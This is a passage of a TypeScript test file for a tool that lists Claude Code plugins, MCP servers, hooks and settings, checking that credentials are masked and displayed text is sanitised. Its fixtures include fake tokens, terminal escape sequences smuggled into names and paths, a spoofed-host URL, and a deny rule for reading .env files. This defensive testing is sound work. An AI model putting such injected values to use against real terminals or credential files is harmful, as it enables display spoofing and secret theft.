import { expect, mock, test } from 'claude-code/testing'
import type { Engine, TestBody } from 'claude-code/testing'

import { drawStack } from '../hooks/stack/draw'
import { isRandom, splitLine } from '../hooks/stack/command'
import {
  buildStack,
  cellsOf,
  commandText,
  drawFailure,
  fit,
  fitPath,
  frontmatter,
  hostOf,
  isProblem,
  ordered,
  parseMcpJson,
  plainWords,
  pluginOf,
  problemCount,
  problemWords,
  ruleText,
  safe,
  scopeOf,
  sectionsOf,
  setterOf,
  shortPath,
  valueText,
  winnerOf,
  withPlugin,
} from '../hooks/stack/model'
import type { Registration, StackRaw } from '../hooks/stack/model'
import type { StackItem, StackSnapshot } from '../types'
import { SURFACES, sidebar, tab, turnedTo } from './kit'

type On = Parameters<TestBody>[1]

const HOME = '/home/me'
const ROOT = '/work/repo'
// Made-up credentials, put together as the test runs.
const TOKEN = 'ghp' + '_' + 'x'.repeat(36)
const KEY = ['Zq7', 'Lm2', 'Rt9', 'Xw4', 'Kp8'].join('')
const hm = (ms: number) => `${String(new Date(ms).getHours()).padStart(2, '0')}:${String(new Date(ms).getMinutes()).padStart(2, '0')}`

// ── words and secrets ──

test("the engine's words for where a thing comes from read as scopes", () => {
  expect(scopeOf('policySettings')).toBe('managed')
  expect(scopeOf('projectSettings')).toBe('project')
  expect(scopeOf('userSettings')).toBe('user')
  expect(scopeOf('localSettings')).toBe('local')
  expect(scopeOf('flagSettings')).toBe('flag')
  expect(scopeOf('built-in')).toBe('built in')
  expect(scopeOf('builtin')).toBe('built in')
  expect(scopeOf('AutoMem')).toBe('auto memory')
  expect(scopeOf('Project')).toBe('project')
  expect(scopeOf('someNewSource')).toBe('someNewSource')
  // plain() takes out the escape character, or the whole sequence once the Band's change is merged.
  expect(scopeOf('\x1b[31mred')).toMatch(/^(\[31m)?red$/)
})

test('paths read from the project, from home, or whole', () => {
  expect(shortPath(`${ROOT}/.claude/agents/a.md`, HOME, ROOT)).toBe('.claude/agents/a.md')
  expect(shortPath(`${HOME}/.claude/CLAUDE.md`, HOME, ROOT)).toBe('~/.claude/CLAUDE.md')
  expect(shortPath('/etc/claude/managed.md', HOME, ROOT)).toBe('/etc/claude/managed.md')
  expect(shortPath(`${ROOT}/x\x1b]8;;evil\x07.md`, HOME, ROOT)).toMatch(/^x( \]8;;evil)? \.md$/)
})

test("a definition file's name and description come from its frontmatter", () => {
  expect(frontmatter('---\nname: reviewer\ndescription: "Reviews diffs"\n---\nbody')).toEqual({ name: 'reviewer', description: 'Reviews diffs' })
  expect(frontmatter("\uFEFF---\r\nname: 'quoted'\r\n---\r\n")).toEqual({ name: 'quoted' })
  expect(frontmatter('no block here\nname: not-this')).toEqual({})
  expect(frontmatter('---\nname: a\n---\nname: after-the-block')).toEqual({ name: 'a' })
})

test('.mcp.json keeps the names of env and headers, never their values', () => {
  const defs = parseMcpJson({ mcpServers: { db: { command: 'npx', args: ['db-mcp', '--token', TOKEN], env: { DB_PASSWORD: 'hunter2' } }, web: { url: 'https://me:pw@mcp.example.com/sse?key=abc', headers: { Authorization: `Bearer ${TOKEN}` } } } })
  expect(defs.map(d => d.name)).toEqual(['db', 'web'])
  expect(defs[0]?.envNames).toEqual(['DB_PASSWORD'])
  expect(defs[1]?.headerNames).toEqual(['Authorization'])
  expect(JSON.stringify(defs)).not.toContain('hunter2')
  expect(JSON.stringify(defs)).not.toContain('Bearer')
  expect(parseMcpJson(null)).toEqual([])
  expect(parseMcpJson({ mcpServers: 'nope' })).toEqual([])
})

test('a command shows what is known to be harmless: variables set in front by name, the program, the script, flag names, hosts', () => {
  expect(commandText('API_KEY=s3cret node', ['server.js', '--token', 'abc'])).toBe('API_KEY=… node server.js --… …')
  expect(commandText('npx', ['-y', '@modelcontextprotocol/server-github'])).toBe('npx -y @modelcontextprotocol/server-github')
  expect(commandText('docker', ['run', '-i', '--rm', '-e', 'GITHUB_TOKEN', 'ghcr.io/github/github-mcp-server'])).toBe('docker run -i --rm -e … ghcr.io/github/github-mcp-server')
  expect(commandText('npx', ['-y', 'db-mcp', '--password', 'hunter2', '--port', '5432'])).toBe('npx -y db-mcp --… … --… …')
  expect(commandText('cd ~/src && git push origin main')).toBe('cd … && git push …')
  expect(commandText('curl -H "Authorization: Bearer abc.def" https://api.example.com/v1?key=x')).toBe('curl -H … https://api.example.com/…')
  expect(commandText('TOKEN=$(cat ~/.t) run')).toBe('TOKEN=… run')
  expect(commandText('env -u HOME FOO=bar ~/bin/hook.sh --quiet')).toBe('env -u HOME FOO=… ~/bin/hook.sh --…')
  expect(commandText('')).toBe('')
  expect(hostOf('https://me:pw@mcp.example.com/sse?key=abc')).toBe('mcp.example.com')
  expect(hostOf('not a url')).toBe('')
})

test('a line is split as a shell would: quotes group, operators stand apart, output is one word', () => {
  expect(splitLine(`a "b c" 'd e' f\\ g $(h "i j") \`k\` && l`).map(t => t.text)).toEqual(['a', 'b c', 'd e', 'f g', '$(h "i j")', '`k`', '&&', 'l'])
  expect(splitLine('a|b;c').map(t => [t.text, t.isSeparator])).toEqual([['a', false], ['|', true], ['b', false], [';', true], ['c', false]])
})

test('a word looks random when letters and digits, or cases, turn back and forth', () => {
  for (const w of [KEY, 'a8f3k2j9d0x7', 'ZqLmRtXwKpNb', 'deadbeef12345678cafe0000', TOKEN]) expect(isRandom(w)).toBe(true)
  for (const w of ['server', 'python3', 'sha256sum', 'getHTTPResponseCode', 'github-mcp-server', 'v1']) expect(isRandom(w)).toBe(false)
})

test('a setting says its value safely: secrets as set, env by name, lists and objects counted, other strings only where known', () => {
  expect(valueText('apiKeyHelper', '/bin/key')).toBe('set (hidden)')
  expect(valueText('authToken', '')).toBe('not set')
  expect(valueText('awsAuthRefresh', 'aws sso login')).toBe('aws sso …')
  expect(valueText('env', { GITHUB_TOKEN: TOKEN, EDITOR: 'vim' })).toBe('2 variables: GITHUB_TOKEN, EDITOR')
  expect(valueText('permissions', { allow: ['a', 'b'], deny: ['c'], defaultMode: 'plan' })).toBe('allow 2 · deny 1 · mode plan')
  expect(valueText('enabledPlugins', { 'a@m': true, 'b@m': false, 'c@m': true })).toBe('2 on · 1 off')
  expect(valueText('statusLine', { type: 'command', command: 'TOKEN=abc ~/bin/line' })).toBe('TOKEN=… ~/bin/line')
  expect(valueText('model', `opus ${TOKEN}`)).toBe('opus …')
  expect(valueText('model', 'claude-opus-4-5[1m]')).toBe('claude-opus-4-5[1m]')
  expect(valueText('cleanupPeriodDays', 30)).toBe('30')
  expect(valueText('includeCoAuthoredBy', false)).toBe('false')
  expect(valueText('additionalDirectories', ['a', 'b', 'c'])).toBe('3 items')
  expect(valueText('sandbox', { a: 1 })).toBe('1 key')
  // A string under a key not known to hold something harmless is said to be set.
  expect(valueText('someNewSetting', `value ${KEY}`)).toBe('set (not shown)')
})

test('the value that counts comes from the highest source that holds it', () => {
  const layers = [
    { source: 'user' as const, settings: { model: 'opus', permissions: { allow: ['a'] } } },
    { source: 'project' as const, settings: { model: 'sonnet', permissions: { allow: ['b'] } } },
    { source: 'local' as const, settings: {} },
  ]
  expect(winnerOf('model', 'sonnet', layers)).toEqual({ scope: 'project', others: ['user'], isJoined: false })
  // The engine may keep the stricter, lower value: the source that holds it counts.
  expect(winnerOf('model', 'opus', layers)).toEqual({ scope: 'user', others: ['project'], isJoined: false })
  expect(winnerOf('permissions', { allow: ['a', 'b'] }, layers)).toEqual({ scope: 'several', others: ['user', 'project'], isJoined: true })
  expect(winnerOf('fromAPlugin', true, layers)).toEqual({ scope: 'plugin', others: [], isJoined: false })
  // A value no file holds came from somewhere the cockpit doesn't read: it can't say where.
  expect(winnerOf('model', 'haiku', layers)).toEqual({ scope: 'unknown', others: ['user', 'project'], isJoined: false })
  expect(setterOf('enabledPlugins', 'a@m', true, [{ source: 'user', settings: { enabledPlugins: { 'a@m': true } } }, { source: 'project', settings: { enabledPlugins: { 'b@m': true } } }])).toBe('user')
})

// ── the snapshot ──

const raw = (over: Partial<StackRaw> = {}): StackRaw => ({
  root: ROOT,
  home: HOME,
  plugins: [
    { name: 'cockpit', scope: 'session', state: 'enabled' },
    { name: 'broken', scope: 'user', state: 'failed' },
    { name: 'quiet', scope: 'project', state: 'disabled' },
  ],
  servers: [
    { name: 'linear', scope: 'user', state: 'needs-auth' },
    { name: 'db', scope: 'project', state: 'connected' },
    { name: 'slow', scope: 'user', state: 'pending' },
  ],
  breakdown: {
    isOk: true,
    value: {
      skills: { totalSkills: 4, includedSkills: 3, tokens: 900, skillFrontmatter: [{ name: 'deploy-check', source: 'projectSettings', tokens: 400 }, { name: 'notes', source: 'userSettings', tokens: 200 }, { name: 'p:tool', source: 'plugin', pluginName: 'cockpit', tokens: 300 }] },
      agents: [{ agentType: 'code-reviewer', source: 'projectSettings', tokens: 210 }],
      memoryFiles: [{ path: `${ROOT}/CLAUDE.md`, type: 'Project', tokens: 2100 }, { path: `${HOME}/.claude/memory/a.md`, type: 'AutoMem', tokens: 300 }],
      mcpTools: [{ name: 'mcp__db__q', serverName: 'db', tokens: 400, isLoaded: true }, { name: 'mcp__db__r', serverName: 'db', tokens: 100, isLoaded: false }],
    },
  },
  commands: { isOk: true, value: [{ name: 'ship-it', description: 'Push and open a PR', source: 'user' }, { name: 'help', description: 'Show help', source: 'builtin' }, { name: 'mcp', description: 'Manage MCP', source: 'builtin' }] },
  layers: [
    { source: 'user', settings: { isOk: true, value: { model: 'opus', outputStyle: 'Explanatory', hooks: { PreToolUse: [{ matcher: 'Bash', hooks: [{ type: 'command', command: `GH=${TOKEN} ~/bin/guard.sh` }] }] } } } },
    { source: 'project', settings: { isOk: true, value: { model: 'sonnet', enabledPlugins: { 'cockpit@local': true, 'gone@market': true } } } },
    { source: 'local', settings: { isOk: true, value: { outputStyle: 'Terse' } } },
    { source: 'flag', settings: { isOk: true, value: {} } },
    { source: 'policy', settings: { isOk: true, value: {} } },
  ],
  merged: { isOk: true, value: { model: 'sonnet', outputStyle: 'Terse', hooks: {}, enabledPlugins: { 'cockpit@local': true, 'gone@market': true } } },
  files: {
    agents: [
      { scope: 'project', name: 'code-reviewer', description: 'Reviews this repo', path: `${ROOT}/.claude/agents/code-reviewer.md` },
      { scope: 'user', name: 'code-reviewer', description: 'The old one', path: `${HOME}/.claude/agents/code-reviewer.md` },
      { scope: 'user', name: 'lost', description: '', path: `${HOME}/.claude/agents/lost.md` },
    ],
    skills: [
      { scope: 'project', name: 'deploy-check', description: 'Checks a deploy', path: `${ROOT}/.claude/skills/deploy-check/SKILL.md` },
      { scope: 'user', name: 'deploy-check', description: 'Older', path: `${HOME}/.claude/skills/deploy-check/SKILL.md` },
    ],
    commands: [
      { scope: 'project', name: 'ship-it', description: 'Push and open a PR', path: `${ROOT}/.claude/commands/ship-it.md` },
      { scope: 'user', name: 'ship-it', description: 'Mine', path: `${HOME}/.claude/commands/ship-it.md` },
    ],
    styles: [{ scope: 'user', name: 'Terse', description: 'Short answers', path: `${HOME}/.claude/output-styles/terse.md` }],
  },
  mcpJson: { isOk: true, value: [{ name: 'db', command: 'npx', args: ['db-mcp', '--password', 'hunter2'], envNames: ['DB_PASSWORD'], envCount: 1, headerNames: [], headerCount: 0 }, { name: 'ghost', url: 'https://mcp.example.com', args: [], envNames: [], envCount: 0, headerNames: [], headerCount: 0 }] },
  ...over,
})

const REG: Registration = {
  name: 'cockpit',
  root: `${HOME}/src/agent-kit`,
  provenance: 'cockpit@inline',
  version: '0.1.0',
  provides: {
    modules: [{ path: 'hooks/register.tsx' }],
    hooks: [{ event: 'Stop', type: 'command', command: `TOKEN=${TOKEN} notify-send done` }],
    mcpServers: [{ name: 'helper', type: 'stdio', target: 'node', args: ['srv.js', '--token', 'abc'] }],
    skills: ['p:tool'],
    commands: ['stack', 'cache'],
    agents: [],
    outputStyles: ['cockpit:quiet'],
  },
}

const find = (items: readonly StackItem[], kind: string, name: string, scope?: string) => items.find(i => i.kind === kind && i.name === name && (scope === undefined || i.scope === scope))

test('plugins: on, off and failed as the engine lists them, and one the settings name that never loaded', () => {
  const s = buildStack(raw(), [pluginOf(REG)], 1)
  expect(find(s.items, 'plugins', 'cockpit')).toMatchObject({ state: 'active', scope: 'session', detail: '1 skill · 2 commands · 1 server · 1 hook · hooks module · 1 output style' })
  expect(find(s.items, 'plugins', 'cockpit')?.more).toContain('Defined in: ~/src/agent-kit')
  expect(find(s.items, 'plugins', 'broken')).toMatchObject({ state: 'failed', stateText: 'failed to load', detail: "what it brings wasn't heard" })
  // The cockpit hears no plugin load before itself, so of its own row it says what it is.
  expect(find(buildStack(raw(), [], 1).items, 'plugins', 'cockpit')).toMatchObject({ state: 'active', detail: "what you're looking at" })
  expect(find(s.items, 'plugins', 'quiet')).toMatchObject({ state: 'off' })
  expect(find(s.items, 'plugins', 'gone')).toMatchObject({ state: 'unknown', stateText: 'not loaded', scope: 'project' })
})

test('a plugin set on but not loaded is given the scope that sets it on, though two scopes each enable plugins', () => {
  const layers: StackRaw['layers'] = [
    { source: 'user', settings: { isOk: true, value: { enabledPlugins: { 'mine@m': true } } } },
    { source: 'project', settings: { isOk: true, value: { enabledPlugins: { 'gone@market': true } } } },
  ]
  const s = buildStack(raw({ layers, merged: { isOk: true, value: { enabledPlugins: { 'mine@m': true, 'gone@market': true } } } }), [], 1)
  expect(find(s.items, 'plugins', 'mine')).toMatchObject({ stateText: 'not loaded', scope: 'user' })
  expect(find(s.items, 'plugins', 'gone')).toMatchObject({ stateText: 'not loaded', scope: 'project' })
})

test('servers: their state, their tools and cost, and where a project one is defined, masked', () => {
  const s = buildStack(raw(), [], 1)
  expect(find(s.items, 'servers', 'linear')).toMatchObject({ state: 'auth', stateText: 'needs sign-in' })
  expect(find(s.items, 'servers', 'linear')?.more).toContain('Sign in from /mcp.')
  expect(find(s.items, 'servers', 'slow')).toMatchObject({ state: 'pending', stateText: 'connecting' })
  const db = find(s.items, 'servers', 'db')
  expect(db).toMatchObject({ state: 'active', detail: '2 tools, 1 loaded on demand', tokens: 500 })
  expect(db?.more).toContain('Runs: npx db-mcp --… …')
  expect(db?.more).toContain('Environment: DB_PASSWORD (values hidden)')
  expect(find(s.items, 'servers', 'ghost')).toMatchObject({ state: 'unknown', stateText: 'not loaded', scope: 'project' })
  expect(JSON.stringify(s)).not.toContain('hunter2')
})

test('a .mcp.json server that the engine lists at another scope is shown shadowed by it', () => {
  const s = buildStack(raw({ servers: [{ name: 'db', scope: 'local', state: 'connected' }] }), [], 1)
  expect(find(s.items, 'servers', 'db', 'local')).toMatchObject({ state: 'active' })
  expect(find(s.items, 'servers', 'db', 'project')).toMatchObject({ state: 'shadowed', stateText: 'shadowed by local', detail: 'the local one counts' })
  expect(find(s.items, 'servers', 'db', 'project')?.more).toContain('Runs: npx db-mcp --… …')
})

test('a second agent, skill or command of one name at another scope is shadowed by the one that counts', () => {
  const s = buildStack(raw(), [], 1)
  expect(find(s.items, 'agents', 'code-reviewer', 'project')).toMatchObject({ state: 'active', detail: 'Reviews this repo', tokens: 210 })
  expect(find(s.items, 'agents', 'code-reviewer', 'project')?.more).toContain('Shadows: user (~/.claude/agents/code-reviewer.md)')
  expect(find(s.items, 'agents', 'code-reviewer', 'user')).toMatchObject({ state: 'shadowed', stateText: 'shadowed by project' })
  expect(find(s.items, 'agents', 'lost', 'user')).toMatchObject({ state: 'unknown', stateText: 'not listed' })
  expect(find(s.items, 'skills', 'deploy-check', 'user')).toMatchObject({ state: 'shadowed', stateText: 'shadowed by project' })
  // A command of the person's own: the file whose description the engine gave is the one that counts.
  expect(find(s.items, 'commands', '/ship-it', 'project')).toMatchObject({ state: 'active', detail: 'Push and open a PR' })
  expect(find(s.items, 'commands', '/ship-it', 'user')).toMatchObject({ state: 'shadowed', stateText: 'shadowed by project' })
  expect(find(s.items, 'commands', '/help')).toMatchObject({ state: 'active', scope: 'built in' })
})

test("a command of the person's own whose file isn't found is said to be user or project, not user", () => {
  const s = buildStack(raw({ files: { ...raw().files, commands: [] } }), [], 1)
  expect(find(s.items, 'commands', '/ship-it')).toMatchObject({ scope: 'user or project' })
})

test("skills the listing's budget left out are said, as a section's note", () => {
  const s = buildStack(raw(), [], 1)
  expect(s.notes).toContainEqual({ kind: 'skills', text: "1 skill left out of the listing Claude reads: its token budget ran out.", isProblem: true })
})

test('hooks: each one by its event and matcher, masked; off when the settings turn hooks off', () => {
  const on = buildStack(raw(), [pluginOf(REG)], 1)
  const guard = find(on.items, 'hooks', 'PreToolUse · Bash')
  expect(guard).toMatchObject({ state: 'active', scope: 'user', detail: 'GH=… ~/bin/guard.sh' })
  expect(find(on.items, 'hooks', 'Stop')).toMatchObject({ scope: 'plugin', detail: 'TOKEN=… notify-send …' })
  expect(find(on.items, 'hooks', 'cockpit')).toMatchObject({ detail: 'hooks module hooks/register.tsx', state: 'active' })
  expect(on.notes.find(n => n.kind === 'hooks')?.text).toBe("Hooks of 2 plugins aren't listed: the cockpit didn't hear them load.")
  const merged = { isOk: true as const, value: { disableAllHooks: true } }
  const off = buildStack(raw({ merged }), [], 1)
  expect(find(off.items, 'hooks', 'PreToolUse · Bash')).toMatchObject({ state: 'off', stateText: 'off: disableAllHooks' })
  const managed = raw()
  const layers = managed.layers.map(l => (l.source === 'policy' ? { source: l.source, settings: { isOk: true as const, value: { allowManagedHooksOnly: true } } } : l))
  expect(find(buildStack({ ...managed, layers }, [], 1).items, 'hooks', 'PreToolUse · Bash')).toMatchObject({ state: 'off', stateText: 'off: managed hooks only' })
  expect(JSON.stringify(on)).not.toContain(TOKEN)
})

test("a failed plugin's hooks can't be told to run: unknown, not off", () => {
  const s = buildStack(raw(), [pluginOf({ ...REG, name: 'broken' })], 1)
  const hooks = s.items.filter(i => i.kind === 'hooks' && i.scope === 'plugin')
  expect(hooks.length).toBeGreaterThan(0)
  for (const h of hooks) expect(h).toMatchObject({ state: 'unknown', stateText: 'plugin failed to load' })
})

test('a plugin with two hooks modules gets a row for each', () => {
  const s = buildStack(raw(), [pluginOf({ ...REG, provides: { ...REG.provides, modules: [{ path: 'hooks/a.ts' }, { path: 'hooks/b.ts' }] } })], 1)
  expect(s.items.filter(i => i.kind === 'hooks' && i.name === 'cockpit').map(i => i.detail)).toEqual(['hooks module hooks/a.ts', 'hooks module hooks/b.ts'])
})

test('memory files with their cost; the output style that counts, the one it overrides, and those not in use', () => {
  const s = buildStack(raw(), [pluginOf(REG)], 1)
  expect(find(s.items, 'memory', 'CLAUDE.md')).toMatchObject({ state: 'active', scope: 'project', tokens: 2100, detail: '' })
  // The scope says auto memory; the engine's own word for it isn't said again.
  expect(find(s.items, 'memory', '~/.claude/memory/a.md')).toMatchObject({ scope: 'auto memory', detail: '' })
  expect(find(s.items, 'styles', 'Terse')).toMatchObject({ state: 'active', scope: 'local', detail: 'Short answers' })
  expect(find(s.items, 'styles', 'Terse')?.more).toContain('Overrides: user (Explanatory)')
  expect(find(s.items, 'styles', 'Explanatory')).toMatchObject({ state: 'shadowed', stateText: 'shadowed by local', scope: 'user' })
  expect(find(s.items, 'styles', 'cockpit:quiet')).toMatchObject({ state: 'off', stateText: 'not in use', scope: 'plugin' })
  const plainStyle = buildStack(raw({ layers: [], merged: { isOk: true, value: {} } }), [], 1)
  expect(find(plainStyle.items, 'styles', 'default')).toMatchObject({ state: 'active', scope: 'built in' })
})

test('settings: the value that counts, its scope, and what it overrides', () => {
  const s = buildStack(raw(), [], 1)
  const model = find(s.items, 'settings', 'model')
  expect(model).toMatchObject({ scope: 'project', detail: 'sonnet' })
  expect(model?.more).toContain('Overrides: user (opus)')
  // Hooks and the output style have sections of their own.
  expect(find(s.items, 'settings', 'hooks')).toBeUndefined()
  expect(find(s.items, 'settings', 'outputStyle')).toBeUndefined()
})

test('a setting whose value no file holds says so, and claims no reason', () => {
  const s = buildStack(raw({ merged: { isOk: true, value: { model: 'haiku' } } }), [], 1)
  expect(find(s.items, 'settings', 'model')).toMatchObject({ scope: 'unknown', detail: 'haiku' })
  expect(find(s.items, 'settings', 'model')?.more).toEqual(['Value: haiku', 'From: no settings file holds this value', 'Files hold: user (opus), project (sonnet)'])
})

test('what the engine could not say is said, never drawn as an empty list', () => {
  const s = buildStack(
    raw({ plugins: undefined, servers: undefined, breakdown: { isOk: false, why: 'no session bound' }, commands: { isOk: false, why: 'unavailable' }, merged: { isOk: false, why: 'locked' }, mcpJson: { isOk: false, why: "it isn't JSON" } }),
    [],
    1,
  )
  const words = s.notes.map(n => `${n.kind}: ${n.text}`)
  expect(words).toContain('plugins: The engine serves no plugin list here: it may be kept on another machine.')
  expect(words).toContain('servers: The engine serves no server list here: it may be kept on another machine.')
  expect(words).toContain("skills: The context breakdown couldn't be read: no session bound")
  expect(words).toContain("commands: The commands couldn't be listed: unavailable")
  expect(words).toContain("settings: The merged settings couldn't be read: locked")
  expect(words).toContain(".mcp.json couldn't be read: it isn't JSON".replace(/^/, 'servers: '))
})

test('past 300 of a kind, the rest is said to be left out', () => {
  const many = Array.from({ length: 2_000 }, (_, i) => ({ name: `c${i}`, description: '', source: 'builtin' }))
  const s = buildStack(raw({ commands: { isOk: true, value: many } }), [], 1)
  expect(s.items.filter(i => i.kind === 'commands' && i.scope === 'built in')).toHaveLength(300)
  expect(s.notes).toContainEqual({ kind: 'commands', text: '1,700 more commands not listed: the tab keeps the first 300.', isProblem: false })
})

test('nothing is left out unsaid: servers, names, arguments, hooks, lines and what a plugin brought', () => {
  // .mcp.json: every server kept, so a cut is said; names past 30, and arguments past what a line shows.
  const env = Object.fromEntries(Array.from({ length: 35 }, (_, i) => [`VAR_${i}`, 'x']))
  const defs = parseMcpJson({ mcpServers: Object.fromEntries(Array.from({ length: 310 }, (_, i) => [`s${i}`, { command: 'npx', args: Array(70).fill('test'), env }])) })
  expect(defs.length).toBe(310)
  expect(defs[0]).toMatchObject({ envCount: 35 })
  const servers = buildStack(raw({ servers: [], mcpJson: { isOk: true, value: defs } }), [], 1)
  expect(servers.notes.map(n => n.text)).toContain('10 more servers of .mcp.json not listed: the tab keeps the first 300.')
  const s0 = find(servers.items, 'servers', 's0')
  expect(s0?.more.find(l => l.startsWith('Environment:'))).toContain(', and 5 more (values hidden)')
  expect(s0?.more.find(l => l.startsWith('Runs:'))?.endsWith('…')).toBe(true)
  // Hooks: every one counted, the first 300 listed.
  const many = { PreToolUse: [{ matcher: 'Bash', hooks: Array.from({ length: 25 }, (_, i) => ({ type: 'command', command: `echo ${i}` })) }], Stop: [{ hooks: Array.from({ length: 290 }, () => ({ type: 'command', command: 'true' })) }] }
  const hooks = buildStack(raw({ layers: [{ source: 'user', settings: { isOk: true, value: { hooks: many } } }] }), [], 1)
  expect(hooks.items.filter(i => i.kind === 'hooks' && i.scope === 'user').length).toBe(300)
  expect(hooks.notes.map(n => n.text)).toContain('15 more hooks of the settings not listed: the tab keeps the first 300.')
  // A plugin that brought more than its lists keep says how many.
  const big = pluginOf({ ...REG, provides: { ...REG.provides, skills: Array.from({ length: 250 }, (_, i) => `skill-${i}`), modules: Array.from({ length: 25 }, (_, i) => ({ path: `hooks/m${i}.ts` })) } })
  const withBig = buildStack(raw(), [big], 1)
  const row = find(withBig.items, 'plugins', 'cockpit')
  expect(row?.detail).toContain('250 skills')
  expect(row?.detail).toContain('25 hooks modules')
  expect(row?.more.find(l => l.startsWith('Skills:'))).toContain('and 238 more')
  expect(withBig.notes.map(n => n.text)).toContain('5 more hooks modules of cockpit not listed: the tab keeps the first 100 hooks and 20 modules of a plugin.')
  // A plugin's own matcher is read as the settings' are.
  expect(pluginOf({ ...REG, provides: { ...REG.provides, hooks: [{ event: 'PreToolUse', matcher: `Bash|${KEY}`, type: 'command', command: 'x' }] } }).hooks[0]?.name).not.toContain(KEY)
  // A pressed row past its lines says how many more.
  const shadows = Array.from({ length: 20 }, (_, i) => ({ scope: (i ? 'user' : 'project') as 'user' | 'project', name: 'code-reviewer', description: '', path: `${ROOT}/x${i}.md` }))
  const agent = find(buildStack(raw({ files: { ...raw().files, agents: shadows } }), [], 1).items, 'agents', 'code-reviewer')
  expect(agent?.more.length).toBe(14)
  expect(agent?.more.at(-1)).toBe('and 7 more lines')
})

test('a frontmatter cut by the read loses its last line, not a piece of it', () => {
  expect(frontmatter('---\nname: a\ndescription: the start of a long one', true)).toEqual({ name: 'a' })
  expect(frontmatter('---\nname: a\ndescription: whole\n---\nbody that was cut', true)).toEqual({ name: 'a', description: 'whole' })
  expect(frontmatter('---\nname: a\ndescription: whole')).toEqual({ name: 'a', description: 'whole' })
})

test('a section lists what needs a look first, then by scope and name; filters keep active or problems', () => {
  const s = buildStack(raw(), [pluginOf(REG)], 1)
  expect(ordered(s.items.filter(i => i.kind === 'plugins')).map(i => i.state)).toEqual(['failed', 'unknown', 'active', 'off'])
  const problems = sectionsOf(s, 'problems')
  expect(problems.every(sec => sec.items.every(i => isProblem(i.state)))).toBe(true)
  const active = sectionsOf(s, 'active')
  expect(active.every(sec => sec.items.every(i => i.state === 'active'))).toBe(true)
  const plugins = sectionsOf(s, 'all').find(sec => sec.kind === 'plugins')
  expect(plugins).toMatchObject({ total: 4, problems: 2 })
  expect(problemWords(plugins?.all ?? [])).toBe('1 failed · 1 not loaded')
  expect(problemWords(s.items.filter(i => i.kind === 'commands' && i.name === '/ship-it').map(i => ({ ...i, state: 'unknown' as const, stateText: i.scope })))).toBe('2 state unknown')
  // The head counts the notes that are problems too.
  expect(problemCount(s)).toBe(s.items.filter(i => isProblem(i.state)).length + 1)
})

test("the engine's permission rows stand first in Settings, whatever their scope", () => {
  const value = Object.fromEntries(['model', 'includeCoAuthoredBy', 'cleanupPeriodDays', 'alwaysThinkingEnabled', 'theme', 'spinnerTipsEnabled', 'autoUpdates', 'enableAllProjectMcpServers', 'forceLoginMethod', 'statusLine'].map(k => [k, 'x']))
  const s = buildStack(
    raw({
      layers: [{ source: 'project', settings: { isOk: true, value } }],
      merged: { isOk: true, value },
      mode: 'default',
      rules: {
        rules: [
          { behavior: 'deny', rule: 'Bash(git push --force)', source: 'user' },
          { behavior: 'deny', rule: 'Read(**/.env)', source: 'user' },
          { behavior: 'allow', rule: 'Read', source: 'project' },
        ],
        directories: [],
      },
    }),
    [],
    1,
  )
  const settings = sectionsOf(s, 'all').find(sec => sec.kind === 'settings')
  expect(settings?.items.slice(0, 3).map(i => i.name)).toEqual(['permission mode', 'deny rules', 'allow rules'])
  expect(settings?.items[1]?.detail).toBe('2: Bash(git push --…), Read(**/.env)')
})

test('one id, one row', () => {
  const twice = raw()
  if (twice.breakdown.isOk) twice.breakdown.value.agents = [...twice.breakdown.value.agents, ...twice.breakdown.value.agents]
  const s = buildStack(twice, [], 1)
  expect(s.items.filter(i => i.id === 'agents:project:code-reviewer')).toHaveLength(1)
})

test("a plugin's registration is kept cleaned and masked, its latest word standing", () => {
  const p = pluginOf({ ...REG, name: 'cockpit\x1b[2J' })
  expect(p.name).toMatch(/^cockpit( \[2J)?$/)
  expect(p.hooks).toEqual([{ name: 'Stop', detail: 'TOKEN=… notify-send …' }])
  expect(p.servers).toEqual([{ name: 'helper', target: 'node srv.js --… …' }])
  const list = withPlugin(withPlugin([], pluginOf(REG)), { ...pluginOf(REG), version: '0.2.0' })
  expect(list).toHaveLength(1)
  expect(list[0]?.version).toBe('0.2.0')
})

test('wide characters take two cells and are never split, emoji drawn as one included', () => {
  expect(cellsOf('abc')).toBe(3)
  expect(cellsOf('日本語')).toBe(6)
  expect(cellsOf('✓ ok 🚀')).toBe(7)
  for (const e of ['⚡', '✅', '❌', '☕', '⭐', '⏳', '🚀', '❤️', '👨‍👩‍👧']) expect(cellsOf(e)).toBe(2)
  // Symbols drawn as text stay one cell.
  for (const t of ['✓', '✕', '◆', '○', '━', '…']) expect(cellsOf(t)).toBe(1)
  expect(fit('日本語のスキル', 7)).toBe('日本語…')
  expect(fit('⚡fast⚡', 5)).toBe('⚡fa…')
  expect(fit('short', 10)).toBe('short')
  expect(fit('abcdefgh', 5)).toBe('abcd…')
  expect(fit('anything', 0)).toBe('')
})

test('a path is cut in the middle, so its file name stays', () => {
  const path = '~/.claude/projects/-Users-me-src-agent-kit/memory/feedback_testing.md'
  expect(fitPath(path, 200)).toBe(path)
  expect(fitPath(path, 36)).toBe('~/…/memory/feedback_testing.md')
  expect(fitPath(path, 22)).toBe('…/feedback_testing.md')
  expect(fitPath(path, 12)).toBe('feedback_te…')
})

// ── command lines: the known faults, settled ──

test('an address is read as every client reads it, by its host alone', () => {
  expect(hostOf('https://evil.example\\@trusted.com/')).toBe('evil.example')
  expect(hostOf('https://user:p@ss@real.example/x')).toBe('real.example')
  expect(hostOf('https://[::1]:8080/')).toBe('[::1]')
  expect(hostOf('https://me:pw@mcp.example.com/sse?key=abc')).toBe('mcp.example.com')
  expect(hostOf('http://localhost:3000')).toBe('localhost')
  expect(hostOf('not a url')).toBe('')
  expect(hostOf('https://')).toBe('')
})

// Every place a credential may stand in a command: a value, a part of a word,
// a quoted string, a header, an address, JSON, a heredoc, an output.
const PLACES = (s: string): [string, string[]][] => [
  [`curl -H "Authorization: Bearer ${s}" https://x.example`, []],
  [`curl -H "Authorization: Token ${s}" https://x.example`, []],
  [`curl -H "Cookie: theme=dark; session=${s}" https://x.example`, []],
  [`curl https://x.example/v1?api_key=${s}&x=1`, []],
  [`curl https://me:${s}@x.example/v1`, []],
  [`curl https://x.example/${s}/hook#${s}`, []],
  [`curl -u me:${s} https://x.example`, []],
  [`curl -d '{"token":"${s}"}' https://x.example`, []],
  [`MY_TOKEN="first ${s} of it" node hook.js`, []],
  [`MY_TOKEN=${s} node hook.js`, []],
  [`node hook.js --session-key ${s}`, []],
  [`node hook.js --session-key=${s}`, []],
  [`mysql -p${s} db`, []],
  [`node hook.js <<< "${s}"`, []],
  [`node hook.js ${s}`, []],
